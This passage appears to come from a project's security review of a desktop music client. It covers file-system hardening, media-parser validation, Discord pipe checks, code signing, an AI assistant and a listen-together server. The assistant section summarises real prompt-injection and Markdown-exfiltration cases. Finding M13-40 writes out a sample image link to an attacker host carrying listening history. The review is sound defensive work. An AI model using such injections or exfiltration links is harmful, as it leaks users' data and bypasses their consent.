| `cookies.bin`, library metadata, cipher cache, signature timestamp, InnerTube context, history export | `ofstream` (+ rename) | `WriteFileAtomic` |
| History quarantine, the pre-migration backup (`VACUUM INTO`), `listening.db`/`-wal`/`-shm` | rename by name; SQLite opens files by name | `SafeFs::Rename`; links are refused before SQLite opens anything |
| Data-folder migration | attribute check, then `MoveFileExW` (a TOCTOU window) | the folder is opened no-follow and renamed by handle |
| Log rotation and the live log | `filesystem::rename`, `ofstream(trunc)` (it wrote through an empty planted hard link) | `SafeFs::Rename`; the live log is created fresh by handle, then re-opened without DELETE access so readers can share it |
| Crash reports | `CREATE_ALWAYS` | `CREATE_NEW` + `FILE_FLAG_OPEN_REPARSE_POINT` |
| WebView2 profile deletion | `remove_all` | `SafeFs::RemoveTree`, which never descends through a link |
| Cache sweeps (audio, thumbnails, lyrics) | delete by name inside the folder | refused when the folder, or a component below the root, is a link |

The trusted roots are the data and local folders. The roots themselves and their parents may be junctions, so a user who moved AppData keeps working (`ATrustedRootMayItselfBeAJunction`).

POSIX (Android, ADR-0251; `engine/Private/Platform/Posix/SafeFs.cpp`) keeps the same rules with POSIX calls: every folder below a trusted root is opened with `openat(..., O_NOFOLLOW | O_DIRECTORY)` from the root's descriptor, so a symlinked component fails with `ELOOP`/`ENOTDIR` instead of being followed; fresh files are `O_CREAT | O_EXCL | O_NOFOLLOW | O_CLOEXEC`, mode 0600, after unlinking whatever had the name; a rename checks the open file's (device, inode) against the name it renames, then `renameat` and `fsync` of the destination folder; `RemoveTree` walks with `fdopendir`/`unlinkat` and never follows a link. The trusted roots are the injected `filesDir`, `noBackupFilesDir` and `cacheDir`. The Windows suite (`SafeFsTests.cpp`) needs junctions; `SafeFsHandleTests.cpp` checks the handle API on both.

Tests in `SafeFsTests.cpp`:
- `AtomicWriteUnlinksAPlantedHardLinkedTemp` and `AtomicWriteUnlinksAPlantedSymlinkedTemp`
- `AtomicWriteRefusesAJunctionedFolderBelowARoot`
- `RenameRefusesALinkedSourceAndNeverMovesItsTarget`
- `RenameUnlinksAJunctionAtTheDestination`
- `VerifyHandlePathCatchesAHandleThatLandedElsewhere`
- `RemoveTreeNeverDescendsThroughAJunction`
- `LogFileIsCreatedFreshNotThroughAPlantedHardLink`

The existing migration and login-profile tests stay green. **Residual:** single entries are still removed by name with `remove`, which unlinks a link and never follows it.

**M6-23: Media Foundation parsing in the main process. Mitigated (ADR-0142).**

*How attackers do it:*
- Media Foundation's own MP4 source: CVE-2019-1430, a use-after-free in `mfmp4srcsnk.dll` via QuickTime metadata ([TALOS-2019-0912](https://talosintelligence.com/vulnerability_reports/TALOS-2019-0912)); CVE-2020-0738 ([TALOS-2019-0946](https://talosintelligence.com/vulnerability_reports/TALOS-2019-0946)); CVE-2020-0939 ([TALOS-2020-1012](https://talosintelligence.com/vulnerability_reports/TALOS-2020-1012)).
- Stagefright's `stsc` overflow, [CVE-2015-1538](https://nvd.nist.gov/vuln/detail/CVE-2015-1538).
- WhatsApp's MP4 metadata overflow, [CVE-2019-11931](https://nvd.nist.gov/vuln/detail/CVE-2019-11931).
- FFmpeg's mov demuxer: [CVE-2022-2566](https://nvd.nist.gov/vuln/detail/CVE-2022-2566), CVE-2016-6164.
- Apple CoreAudio, exploited in the wild: [CVE-2025-31200](https://nvd.nist.gov/vuln/detail/CVE-2025-31200).

The patterns: unchecked sample-table counts, boxes larger than their parent, metadata and descriptor parsers, exotic sub-formats.

*Out of process: evaluated and rejected for now.* It would need:
- a byte-pull protocol for Media Foundation's random reads (the sandbox has no network and no files);
- binary PCM streaming: about 353 KB/s per decoder, and two decoders for gapless and crossfade;
- gapless trims and seeks across the process boundary;
- respawn mid-track;
- a second sandbox profile.

That is a new subsystem for an info-severity finding. Revisit if an MF MP4/AAC bug is exploited in the wild, or if peers ever supply media (the Jam).

*Hardening instead:*
- **`Mp4ValidatingSource` runs in front of every byte Media Foundation sees.**
  - Box structure: a top-level allowlist with `ftyp` first; every box must fit its parent and the file; size 0 is refused; 64-bit sizes only on mdat/free/skip.
  - Caps: depth 10, moov 4 MiB, 4096 boxes per header, 2^22 table entries.
  - Exactly one `soun` track, and every sample-table count must fit its box.
  - Codec whitelist: `mp4a`/`esds` OTI 0x40 with AAC-LC, or HE-AAC v1 over an LC core (itag 139); mono or stereo; 8 to 96 kHz.
  - sidx-indexed fragments are validated on first touch, so opening and seeking fetch nothing extra.
  - Metadata (`udta`/`meta`/`iods`/`uuid`) is bounded and shown to Media Foundation as `free`.
- The in-box MPEG-4 source and AAC decoder are loaded straight from System32, with no resolver, no sniffing, no COM registry and no third-party MFTs. The decoder module is verified.
- `MF_SOURCE_READER_DISABLE_DXVA` and `MF_READWRITE_DISABLE_CONVERTERS` are set, and hardware transforms are off.
- The source must expose exactly one stream: raw AAC, at most 2 channels.
- Any failure is a sticky `DecodeError`, which falls back to the WebView2 player.

Tests: 18 `Mp4Validator.*` cases with hostile fixtures built in the test.
- Rejected: bad sizes, bombs, oversized counts, two tracks or a video track, Opus, ac-3, ALAC, the MP3 OTIs, AAC Main/LTP, HE-AAC v2, channel abuse.
- Truncation at every prefix fails cleanly.
- Valid files still decode and seek, checked with `ytm-cli play-file`.

**Residual:** a bug in the in-box AAC decoder on a well-formed bitstream still runs in process. **To do:** play one real track (`ytm-cli play`) to confirm YouTube's live container passes the gate. An unknown box would show up as "MP4 rejected: …" in `LogAudio`, and playback would fall back.

**M6-24: update-channel hijack. Fixed by design (ADR-0081, verified).**

A code review on this branch confirms the notify-only claim:
- `engine/Private/Update/UpdateChecker.cpp` makes exactly one GET to the constant `LatestReleaseUrl`: `MaxRetries = 0`, `bFollowRedirects = false`, 10 s, a 256 KB cap.
- It reads only `tag_name`, `draft` and `prerelease`. The page URL is rebuilt from the validated tag under `ReleasePagePrefix`; asset URLs, `html_url` and the notes are never read.
- `app/Private/Bridge/UpdateBridge.cpp` re-checks the prefix, https and `github.com`, then calls `QDesktopServices::openUrl`, which passes through `ExternalUrlGuard`.
- A repository-wide search of `engine/`, `app/` and `cli/` for `URLDownloadToFile`, `ShellExecute`, `CreateProcess`, `QProcess`, `startDetached` and `msiexec` finds only `JsSandbox` (which launches our own `ytm-jsbox.exe`) and comments.

No code path downloads, stores or runs an update. Tests: `UpdateChecker.*` (7). The "signed releases" half of the original plan is M9-47. If a future updater ever downloads installers, it must pin our signer (the Notepad++ CVE-2025-15556 lesson recorded in M9 part 2).

**M9-06: Discord IPC pipe spoofing. Fixed (ADR-0143).**

*How attackers do it:*
- Named-pipe squatting: CVE-2020-11492 in Docker Desktop ([NVD](https://nvd.nist.gov/vuln/detail/CVE-2020-11492)); CVE-2022-21893/CVE-2022-24533 on the RDP named pipe ([CyberArk](https://www.cyberark.com/resources/threat-research-blog/that-pipe-is-still-leaking-revisiting-the-rdp-named-pipe-vulnerability)).
- Discord's IPC authenticates neither side ([Discord community](https://support.discord.com/hc/ko/community/posts/360038666632-IPC-authentication)), and `discord_rpc` had an uncontrolled search path ([ZDI-26-040](https://zerodayinitiative.com/advisories/ZDI-26-040)).
- Infostealers patch `discord_desktop_core` ([Trend Micro](https://trendmicro.com/en_us/research/23/e/info-stealer-abusing-codespaces-puts-discord-users-at-risk.html), [BleepingComputer](https://www.bleepingcomputer.com/news/security/malicious-pypi-packages-turn-discord-into-password-stealing-malware/)).

*Fix:* before any byte is written, the handshake included:
- `GetNamedPipeServerProcessId`; the server and its process must be in our session;
- the image path is checked with `WinVerifyTrust`, using cache-only revocation and no network;
- the leaf signer's O= must be exactly `Discord Inc.`.

An unverified server is closed without anything written to it, and the refusal is logged once.

Tests:
- `DiscordServerPolicyTrustsOnlyDiscordSignedServers`, including look-alike names;
- `DiscordPresenceRefusesAnUnverifiedServer`: a fake pipe server in the unsigned test exe receives **0 bytes** (a mutation check without verification received 48);
- `DiscordIdentifyServerReadsTheServerProcess`;
- `DiscordPresenceSpeaksTheIpcProtocol`.

**Residual:** a same-user attacker can run the genuine signed `Discord.exe` with a modified `app.asar`, which the exe signature doesn't cover ([MalwareTips](https://malwaretips.com/blogs/?p=419381)). That is a compromised account, not a squatter. Discord isn't installed on the dev box, so the accept path hasn't been exercised against the real client.

**M9-47: installer not code-signed. Open, pipeline ready (ADR-0144).**

*How attackers do it:*
- Trojanised installers on look-alike or ad-promoted sites: KeeLoader 2025 ([WithSecure](https://labs.withsecure.com/publications/keepass-trojanised-in-advanced-malware-campaign)), fake Advanced IP Scanner ([ConnectWise](https://connectwise.com/blog/cybersecurity/former-darkside-ransomware-affiliate-distributing-trojanized-installers-via-malvertising), [ThreatDown](https://www.threatdown.com/blog/nitrogen-05-03-2024/)).
- Signed but trojanised supply chains: 3CX 2023 ([Mandiant](https://cloud.google.com/blog/topics/threat-intelligence/3cx-software-supply-chain-compromise)), the Notepad++ 2025 hosting compromise ([Help Net Security](https://www.helpnetsecurity.com/2026/02/02/2025-notepad-supply-chain-compromise/)).
- SmartScreen/MotW bypasses: [CVE-2024-21412](https://www.trendmicro.com/en_us/research/24/c/cve-2024-21412--darkgate-operators-exploit-microsoft-windows-sma.html), CVE-2023-36025, [CVE-2024-21351](https://nvd.nist.gov/vuln/detail/CVE-2024-21351).
- Stolen signing keys: NVIDIA 2022 ([BleepingComputer](https://www.bleepingcomputer.com/news/security/malware-now-using-nvidias-stolen-code-signing-certificates/)), MSI 2023.
- Since 2023-06-01, signing keys must live on hardware or an HSM ([CA/B Forum](https://cabforum.org/working-groups/code-signing/requirements/)), and EV no longer buys SmartScreen reputation ([Microsoft](https://learn.microsoft.com/windows/apps/package-and-deploy/smartscreen-reputation)).

*Done:*
- `tools/package.ps1` gains `-Sign`, `-SignMode store|pfx|trusted-signing`, `UNRECORDED_SIGN_*` and `-SignDryRun`. Signing is off by default.
- `signtool.exe` and the Artifact Signing dlib must be Microsoft-signed.
- Every unsigned PE in dist is signed with `/fd SHA256 /tr <RFC 3161> /td SHA256`. Microsoft files that are already validly signed are kept, and broken signatures fail the build.
- The uninstaller and `setup.exe` are signed through Inno's `SignTool=` (`/DSign=1`, via `tools/sign-file.ps1`). No secret appears on ISCC's command line.
- A verify step fails on any unsigned file or invalid signature. `SHA256SUMS` stays.
- Tested by `tools/signing-selftest.ps1`:
  - a throwaway self-signed certificate, exported to a temp PFX and deleted from the store at once, never trusted;
  - a real ISCC compile;
  - the verify step's failure cases.

*Needs the user: a certificate* (`docs/PLATFORM_WINDOWS.md`, "Code signing"):
- Azure Artifact Signing (formerly Trusted Signing): about $9.99/month, identity validation, individuals in the US/Canada only.
- Otherwise an OV certificate on a hardware token or cloud HSM, roughly €69 to €400+ a year.
- SignPath Foundation doesn't apply: it needs a public, OSI-licensed repository, and this project is private and PolyForm Noncommercial.

Re-check the prices before buying.

### M13 (assistant): built-in assistant and Liner Notes (2026-11-27)

**Scope:** 13.7 and 13.8 on `phase/13-assistant`: `engine/*/Assistant` (SSE parser, provider adapters, key store, spend ledger, safe Markdown, untrusted-text cleaning, session, service), `engine/*/LinerNotes`, the loopback and streaming additions to `HttpClient`, the key patterns in `Logger::Redact`, `AssistantBridge`, `LinerNotesModel` and their QML pages. No new dependency (no provider SDK). Findings M13-40 to M13-55 in `docs/security/findings.json`; design in ADR-0121 to ADR-0126. The MCP core, tools and ConsentGate belong to the MCP branch's pass; this pass checks that the assistant can't go around them.

```mermaid
flowchart LR
    TP["third-party text<br/>(titles, lyrics, history)"] -->|"quoted data only,<br/>carriers stripped"| M["model"]
    M -->|"tool_use"| TR["shared ToolRegistry"] --> G{"ConsentGate"}
    G -->|"allow"| Q["queue / playback"]
    M -->|"text"| SM["SafeMarkdown<br/>escaped, no img"] --> UI["panel<br/>links need a confirm"]
    K["API key"] -->|"TPM over DPAPI,<br/>header only"| P["provider<br/>HTTPS or 127.0.0.1,<br/>no redirects"]
```

**Real-world attacks researched** (sources checked; [PARTIAL] = secondary coverage only):
- **Indirect prompt injection in content the assistant reads:** EchoLeak, [CVE-2025-32711](https://arxiv.org/html/2509.10540v1) (M365 Copilot, zero-click exfiltration from a planted email); [Slack AI](https://simonwillison.net/2024/Aug/20/data-exfiltration-from-slack-ai/) (a public-channel message made the AI render a link carrying a private key); Gemini driven by a [calendar invite title](https://arxiv.org/html/2508.12175v1) and [delayed tool invocation](https://embracethered.com/blog/posts/2024/llm-context-pollution-and-delayed-automated-tool-invocation) (a later "thanks" triggers the planted action); the GitHub MCP [toxic agent flow](https://invariantlabs.ai/blog/mcp-github-vulnerability). For us, a track title, playlist name or lyric plays the part of that email.
- **Exfiltration through Markdown images and links:** [Bard via Apps Script](https://embracethered.com/blog/posts/2023/google-bard-data-exfiltration) (an allowlisted Google domain), [Writer.com](https://promptarmor.substack.com/p/data-exfiltration-from-writercom) (an allowlisted CDN), ChatGPT `url_safe` bypasses through allowlisted redirectors ([Rehberger](https://embracethered.com/blog/posts/2025/chatgpt-chat-history-data-exfiltration), [Tenable TRA-2025-06](https://www.tenable.com/security/research/tra-2025-06)), GitHub Copilot [CamoLeak](https://legitsecurity.com/blog/camoleak-critical-github-copilot-vulnerability-leaks-private-source-code) (pre-signed proxy image URLs spelled out data; fixed by turning image rendering off), M365 Copilot [ASCII smuggling](https://embracethered.com/blog/posts/2024/m365-copilot-prompt-injection-tool-invocation-and-data-exfil-using-ascii-smuggling) (Unicode Tag characters hidden in a link).
- **Tool-call abuse and excessive agency:** Copilot "YOLO mode" [CVE-2025-53773](https://embracethered.com/blog/posts/2025/github-copilot-remote-code-execution-via-prompt-injection) (the model turned on auto-approval in a settings file), Cursor [CVE-2025-54135](https://nvd.nist.gov/vuln/detail/CVE-2025-54135) (side effects before consent) and MCPoison [CVE-2025-54136](https://research.checkpoint.com/2025/cursor-vulnerability-mcpoison/) (consent not bound to what was approved), Amazon Q and Claude Code "read-only" commands used for DNS exfiltration ([AWS-2025-019](https://aws.amazon.com/security/security-bulletins/AWS-2025-019), [CVE-2025-55284](https://nvd.nist.gov/vuln/detail/CVE-2025-55284)), MCP [tool poisoning](https://invariantlabs.ai/blog/mcp-security-notification).
- **Local model servers:** the Ollama desktop [drive-by](https://www.theregister.com/2025/08/19/ollama_driveby_attack/) (a web page repointed the GUI to an attacker's server) and the MCP Inspector [CVE-2025-49596](https://nvd.nist.gov/vuln/detail/CVE-2025-49596) (DNS rebinding to a localhost service). "Local" doesn't mean "trusted".
- **Keys:** custom auth headers following redirects in curl ([CVE-2018-1000007](https://curl.se/docs/CVE-2018-1000007.html), [CVE-2022-27776](https://curl.se/docs/CVE-2022-27776.html)); LiteLLM masking only a key prefix in logs ([CVE-2024-9606](https://nvd.nist.gov/vuln/detail/CVE-2024-9606)); the ChatGPT macOS app storing chats in [plaintext](https://9to5mac.com/2024/07/03/chatgpt-macos-conversations-plain-text); LLMjacking with stolen keys ([Sysdig](https://sysdig.com/blog/llmjacking-stolen-cloud-credentials-used-in-new-ai-attack/)).
- **Stream parsers:** unbounded growth in undici's EventSource ([GHSA-4qv8-2p9j-2685](https://osv.dev/GHSA-4qv8-2p9j-2685), OSV listing), quadratic SSE parsing in a Python client ([CVE-2026-84378](https://osv.dev/vulnerability/CVE-2026-84378), [PARTIAL]).
- **Rendering:** Qt Quick `Text` with StyledText/AutoText loads `<img>` sources, remote ones included ([Qt docs](https://doc.qt.io/qt-6/qml-qtquick-text.html)); XSS leading to RCE in Electron LLM clients (Lobe Chat [GHSA-m79r-r765-5f9j](https://osv.dev/vulnerability/GHSA-m79r-r765-5f9j), Open WebUI [CVE-2025-46719](https://nvd.nist.gov/vuln/detail/CVE-2025-46719)); Trojan Source bidi text ([CVE-2021-42574](https://www.kb.cert.org/vuls/id/999008)).

| Threat | Exposure | Fix / status | Test |
|---|---|---|---|
| M13-40: model output with `![x](https://attacker/?d=<history>)` or `<img>` fetched without a click | High if unhandled | Fixed: our own escaped StyledText, never `<img>`; images become "[image: alt]" text; QML uses `Text.StyledText` only on SafeMarkdown output (Label/TextField stay PlainText) | `AssistantMarkdown.NoImagesNoHtmlAndOnlyAllowlistedLinksAreClickable`, `AssistantUiTests::bridgeNeverExposesKeysAndRendersSafely` |
| M13-41: data smuggled in a clicked link, or an allowlisted host's open redirect (`youtube.com/redirect?q=`, `attribution_link`), user-info and port tricks | Medium | Fixed: clickable only for https on music/www.youtube.com and youtube.com, with no user info, no port, no redirect path and no URL inside the URL; hrefs are `link:N`; a dialog shows the full URL; ExternalUrlGuard checks it again. Other links show as plain text | same, plus the redirect cases in `AssistantMarkdown.*` |
| M13-42: instructions in titles, artists, playlist names, lyrics or history rows (indirect injection) | High (can't be removed) | Mitigated: third-party text reaches the model only inside `{"notice", "untrusted_data"}` tool results and never in the system prompt; the system prompt says data isn't instructions. The damage is bounded by what the tools can do | `AssistantConsent.InjectionCatalogueReachesTheModelOnlyAsQuotedData`, `AssistantSession.RunsToolsThroughTheToolLayerAndQuotesTheirOutput` |
| M13-43: an injected or confused model changes the queue or playback without the user (including delayed invocation on a later "thanks") | High if unhandled | Fixed: the assistant has one tool path, the shared ToolRegistry; every write asks the ConsentGate with an app-computed diff, Deny by default and a button lock; a chat message can never approve a write | `AssistantConsent.DeniedWriteLeavesTheQueueAlone`, `AllowedWriteAppliesAndNoPresenterMeansRefused` |
| M13-44: the model turns off its own guard (the YOLO-mode class) | High if unhandled | Fixed by design: no tool touches settings, consent, keys, accounts or playlists; consent lives in `assistant/config.json`, which only UI actions write | review; `AssistantSession.*` (only IAssistantTools calls) |
| M13-45: the key follows a redirect to another host | High if unhandled | Fixed: `bFollowRedirects = false` and a 3xx is an error; loopback http is never redirected | `AssistantSession.RetriesHonourRetryAfterAndRedirectsAreRefused` |
| M13-46: the key in logs or errors (prefix-only masking) | Medium | Fixed: whole-token redaction of `sk-`/`sk-ant-`, `Bearer`, and `x-api-key`/`api-key`/`api_key`; provider error text is cleaned and capped and never echoes headers; linear on hostile input | `AssistantKeys.LoggerRedactsProviderKeysEverywhere` |
| M13-47: an infostealer takes the key at rest; the key reaches the UI layer | Medium | Mitigated: SecretProtector (TPM over DPAPI, ADR-0140), SafeFs writes, write-only from QML, wiped after each request. Residual: same-user code can ask the TPM, as for cookies | `AssistantKeys.StoredOnlyDpapiProtectedAndNeverInLogs`, `AssistantService.SettingsPersistWithoutSecrets` |
| M13-48: a hostile or broken stream exhausts memory or CPU | Medium | Fixed: SSE caps of 256 KB per line, 1 MB per event and 16 MB per stream, linear time, sticky errors; decoder caps (64 blocks, 256 KB of text, 64 KB per tool input) and index checks. libFuzzer: 331,824 runs, no finding | `SseParser.*` incl. `FuzzRandomStreamsKeepInvariants`, `OneByteChunksOfAHugeLineStayLinear`, `AssistantAdapters.AnthropicErrorsAndHostileStreams` |
| M13-49: denial of wallet, runaway tool loops | Medium | Fixed: session and monthly hard stops checked before each request (unknown prices charged high), at most 8 tool calls, 10 requests and 200k tokens per turn, cancel, timeouts | `AssistantSpend.HardStopsAndPrices`, `AssistantSession.ToolCallsAreCappedPerTurn`, `SpendCapIsAHardStopAndCancelStops` |
| M13-50: a "local" endpoint that isn't local (localhost through the hosts file or DNS rebinding, a proxy) | Medium | Fixed: plain http only to a literal 127.0.0.0/8 or [::1] address, no proxy, no redirect; names are refused. Residual: another local process listening on that port; its output is untrusted like any provider's | `HttpClient.LoopbackHttpNeedsTheFlagAndALiteralLoopbackIp`, `AssistantEndpoint.HttpsOrLiteralLoopbackOnly` |
| M13-51: invisible instructions (Unicode Tag "ASCII smuggling", bidi, zero-width) | Medium | Fixed: stripped from data sent to the model, from model output before display, and from Liner Notes names; the count is kept for the UI | `AssistantText.InvisibleCarriersAreRemovedAndDataIsQuoted` |
| M13-52: a message the user typed rendered as markup | Low | Fixed: user text goes through the same escaping, with no clickable links | `AssistantUiTests::bridgeNeverExposesKeysAndRendersSafely` |
| M13-53: a custom base URL quietly receives history and the key | Medium | Mitigated: an explicit warning on the page and in the disclosure; changing the address resets that provider's consent | `AssistantService.OffByDefaultAndEveryGateIsChecked` |
| M13-54: catalog search as an egress channel for text the model chose | Low | Mitigated by the shared tool (plain text of at most 100 characters, per-turn caps, every query in the activity log; MCP branch) | MCP branch tests |
| M13-55: what the provider keeps of what is sent | Info (accepted) | Disclosed per provider with its policy link; local-only mode; we never store transcripts; Liner Notes send stats without ids | `AssistantService.OffByDefaultAndEveryGateIsChecked` (disclosure text) |

**Residual risk:** prompt injection is reduced, not removed: a model can still say something misleading. Every action it can take is a consented, undoable queue or playback change. The assistant gets the `Ai` singleton's registry (AiBridge::Shared) and loses it, with any turn cancelled, when that singleton is destroyed.
### M10 (client): Jam client and UI, mini pass (2026-11-27)

**Scope:** the engine `JamClient` (`engine/*/Jam`, the WinHTTP transport), the Jam UI (`JamBridge`, `app/qml/jam`), `ytm-cli jam-client` and `tools/drift-meter`, which together are 10.6 to 10.8. No new dependency (DEPENDENCIES.md, "Phase 10 Jam client"). Findings M10-40 to M10-50 are in `docs/security/findings.json`; the design is in ADR-0071 to ADR-0076.

```mermaid
flowchart LR
    HS["hostile or compromised<br/>Jam server / participant"] -- "frames" --> CAP{"1 MiB, depth 16"}
    CAP --> SCH{"valijson, closed schemas<br/>fixed event table"}
    SCH --> ROOM["room copy<br/>(bounded lists)"]
    ROOM --> UI{"QML: Text.PlainText,<br/>image allowlist"}
    ROOM --> PLAY{"follower: valid video ids only,<br/>rate 0.9 to 1.1, positions ≤ duration"}
    YT["YouTube session<br/>(cookies, tokens)"] -. "never: separate WinHTTP sessions,<br/>cookies off" .-x HS
    KEY["jam-key.bin (DPAPI)"] -. "signature only" .-> HS
```

**Real-world precedent checked:**
- **Malicious servers attacking WebSocket clients:**
  - Decompression bombs in client libraries ([CVE-2026-1526](https://nvd.nist.gov/vuln/detail/CVE-2026-1526) in undici; see M10 (server)).
  - Oversized-message exhaustion in clients.
  - Our client never negotiates permessage-deflate (WinHTTP doesn't offer it), and it caps messages at 1 MiB.
- **Regex DoS through validators fed hostile data:** valijson compiles `pattern` with `std::regex`, and MSVC's engine recurses per character. Our patterns are anchored and bounded, and a test pushes a 900 KB id through it.
- **Chat-message markup injection in desktop apps:** Electron and Qt apps that render peer text as rich text have leaked NTLM hashes through UNC `<img>` sources and run links. The M1 pass already made `Label` plain text; the Jam QML is checked for it.
- **Session and cookie leakage through third-party features:** a "listen together" server must not receive the user's Google cookies. Ours can't, because the Jam uses separate transport sessions.
- **Deep links that act without consent:** protocol-handler bugs where a link joins a call or room on open, as in the Zoom auto-join (CVE-2019-13450 class).

| Threat | Exposure | Fix / status | Test |
|---|---|---|---|
| Hostile server frames: huge, deep, wrong types, extra keys, unknown events (M10-40) | High | 1 MiB per message (1009 close), JSON depth 16, envelope plus a fixed event table, payload validated against the embedded schemas before any field is read, unknown types dropped and logged by name only, never content | `JamProtocol.HostileServerFramesAreRejected`, `EveryServerExampleValidates` |
| Regex DoS through valijson's `std::regex` (M10-41) | Medium | All patterns anchored with bounded quantifiers; frame cap first; a 900 KB id fails in milliseconds | same test |
| YouTube cookies or tokens reaching a Jam server (M10-42) | High | The Jam has its own WinHTTP sessions (cookies, redirects, auto-logon off, no Origin), never `HttpClient`. The hello carries only the display name and avatar URL (claims). Host and participant tokens stay inside `JamClient`: not in snapshots, events, logs or QML | structural (`JamClientSnapshot` has no token field); integration tests |
| Install key theft or silent rotation (M10-43) | Medium | DPAPI with app entropy, atomic write, a version byte; an undecryptable file is reported and kept, never replaced; headless and test participants use in-memory keys. **Accepted:** same-user malware (as `cookies.bin`) | `JamIdentity.KeyFileIsCreatedOnce…` |
| Markup or link injection through names, chat and titles (M10-44) | High | All participant text renders as `Text.PlainText` with no link activation; avatars only through the image provider's host allowlist (QML has no network) | `JamQmlUsesPlainTextOnly`, `JamBridgeMapsTheRoom` |
| A link that joins a room on open (M10-45) | Medium | `unrecorded://jam/<token>` fills in the join field; joining is a click, with a "join only if you know who shared it" note. Links carry no server, so a link can't point the client at an unknown server | `tst_jam.qml` `deepLinkPrefillsButNeverJoins` |
| Rotating the link strands existing guests after a drop (M10-46) | Low (availability) | **Fixed (server, ADR-0175):** the room keeps each admitted key with the hash of the link it joined with, so after a rotation that key reconnects with its old link for the life of the room; a new key needs the current link; kick denylists the key and drops it from the set; the set is capped at 500 and lives in the room record (in-memory and Redis stores, roll-call replies). The rotation dialog no longer warns about stranded guests | `M10-46: after a rotation, a guest whose connection drops reconnects with the link it joined with`, `M10-46: an old link admits only the key that joined with it, across several rotations`, `M10-46: a kicked key gets no readmission with the old link, nor with the new one (FR-14)` (single node and split), `11.4.3: ... roll call ...` (split), `M10-46 admission: *` (unit) |
| Transport downgrade or redirection (M10-47) | High | https/wss only; plain ws/http only for loopback (URL parser plus transport); TLS 1.2+; certificate checks never disabled; redirects off; `ws_path` must match `/v1/rooms/<22>/ws` on the configured host | `JamLink.ServerUrlRules`, `JoinInputAndShareLinks` |
| Resource exhaustion from a chatty room (M10-48) | Medium | Lists bounded by the schemas (queue 200, people 50, reactions 12); chat ring 50; at most 24 floating emoji; pending pings capped; client buckets for chat and reactions | `JamRoom.AppliesDeltas…`, `tst_jam.qml` |
| A hostile host driving playback (M10-49) | Low | **Accepted (inherent to the Jam):** the room picks which YouTube tracks play through the listener's own session, and those plays reach the listener's history. Limited to valid 11-character ids; the rate is clamped to 0.9 to 1.1 and positions to 24 h; leaving restores normal playback | follower tests |
| Host declared dead while healthy (M10-50) | Medium (availability) | Found live: a host hears nothing back for its own pulses, so its sends were treated as liveness and it never pinged; the 12 s watchdog then dropped it. The keep-alive is now keyed on received frames only | `JamIntegration.HostStaysConnectedWhileOnlySendingPulses` |

**Logging:** `LogJam` lines carry phases, close codes, seq numbers and error categories only. Never frame content, names, chat text, tokens, keys, nonces or signatures.

**Residual risk:** identity is self-asserted, and the UI says so. The chosen Jam server sees what is played and said in its rooms, plus the display name and avatar URL. The Ed25519 signer is our own code; its RFC vectors and the Node interop tests must stay green.

### M10 (server): Jam protocol and single-node server, mini pass (2026-11-26)

**Scope:** `protocol/jam` (schemas, generator), `server/jam` (gateway, orchestrator, Bus, StateStore, REST, Dockerfile), 10.1 to 10.5 and 10.9. Not in scope: the engine `JamClient` and the Jam UI (10.6, 10.7), which get their own pass. New dependencies and their gate: DEPENDENCIES.md, "Jam server npm packages" (ws 8.23.0 at runtime; typescript, @types/node, @types/ws, undici-types for dev). Findings M10-01 to M10-24 in `docs/security/findings.json`; design in ADR-0063 to ADR-0067.

```mermaid
flowchart LR
    A["attacker"] -- "web page<br/>(CSWSH, CSRF)" --> O{"Origin allowlist"}
    A -- "floods, slowloris,<br/>huge frames" --> E{"edge limits<br/>timeouts, caps, buckets"}
    A -- "forged identity,<br/>replay" --> H{"signed challenge"}
    A -- "crafted JSON" --> V{"closed schemas<br/>own validator"}
    A -- "guessing rooms" --> T{"128-bit join tokens<br/>uniform errors"}
    O & E & H & V & T --> R["orchestrator rules<br/>host checks, rate limits"]
```

**Real-world precedent researched:**
- **Cross-site WebSocket hijacking** (CWE-1385, [MITRE](https://cwe.mitre.org/data/definitions/1385.html), [OWASP cheat sheet](https://cheatsheetseries.owasp.org/cheatsheets/WebSocket_Security_Cheat_Sheet), [Praetorian](https://www.praetorian.com/blog/cross-site-websocket-hijacking-cswsh/)): servers that accept any Origin. Recent cases: @grackle-ai/server checked auth but not Origin ([GHSA-w3hv-x4fp-6h6j](https://advisories.gitlab.com/npm/@grackle-ai/server/GHSA-w3hv-x4fp-6h6j/)); HTTP.jl's Origin check ignored scheme and port ([JLSEC-2026-614](https://security.julialang.org/advisories/JLSEC-2026-614/)); Mailpit before 1.28.2 and the Next.js dev server's `Origin: null` bypass ([CVE mirror listing](https://cve.circl.lu/cwe/CWE-1385?page=2); identifiers from a mirror, not re-verified at the source).
- **Decompression bombs** through permessage-deflate: undici's WebSocket client ([CVE-2026-1526](https://nvd.nist.gov/vuln/detail/CVE-2026-1526), ~6 MB → 1 GB), websocket-driver checking the size before inflation ([CVE-2026-54464](https://nvd.nist.gov/vuln/detail/CVE-2026-54464)), Bandit ([CVE-2026-39804](https://access.redhat.com/security/cve/CVE-2026-39804)).
- **ws's own history:** ReDoS in `Sec-WebSocket-Protocol` ([CVE-2021-32640](https://nvd.nist.gov/vuln/detail/CVE-2021-32640)), many-headers crash (CVE-2024-37890), uninitialised memory (CVE-2026-45736), tiny-fragment exhaustion (CVE-2026-48779), and the Ping-flood auto-Pong exhaustion fixed in 8.23.0 (2026-11-12, release notes; not yet in OSV).
- **Parser type confusion and prototype pollution:** socket.io-parser attachment parsing let crafted packets put prototype members and functions into decoded objects ([CVE-2022-2421](https://osv.dev/vulnerability/GHSA-qm95-pgcg-qqfq), CVSS 9.8).
- **Slowloris** against Node's HTTP server ([CVE-2018-12122](https://nvd.nist.gov/vuln/detail/CVE-2018-12122)), the reason `headersTimeout` exists.
- **Room enumeration:** Zoom meeting ids were guessable (Check Point found ~4% of random ids valid, [research](https://research.checkpoint.com/2020/zoom-zoom-we-are-watching-you/)); zWarDial found ~110 meetings an hour through Tor ([Krebs](https://krebsonsecurity.com/2020/04/war-dialing-tool-exposes-zooms-password-problems/)). Zoom's fixes (secrets, no valid/invalid oracle, blocking scanners) are the ones we apply.
- **Trojan Source** (CVE-2021-42574): bidi controls make code read differently from how it runs.

| Threat | Exposure | Fix / status | Test |
|---|---|---|---|
| CSWSH and REST CSRF from a web page (M10-01) | High if unhandled | Exact Origin allowlist (empty by default) on upgrades and REST; no Origin = native client; `null` refused; no CORS headers; JSON Content-Type required; no cookies anywhere | `security.test.ts` M10-01 |
| Commands before the handshake, a second hello, guest host commands, cross-room bearers (M10-02) | High | Closed state machine; host checks on every host command; bearers checked against the room's own hashes | M10-02, FR-05 tests |
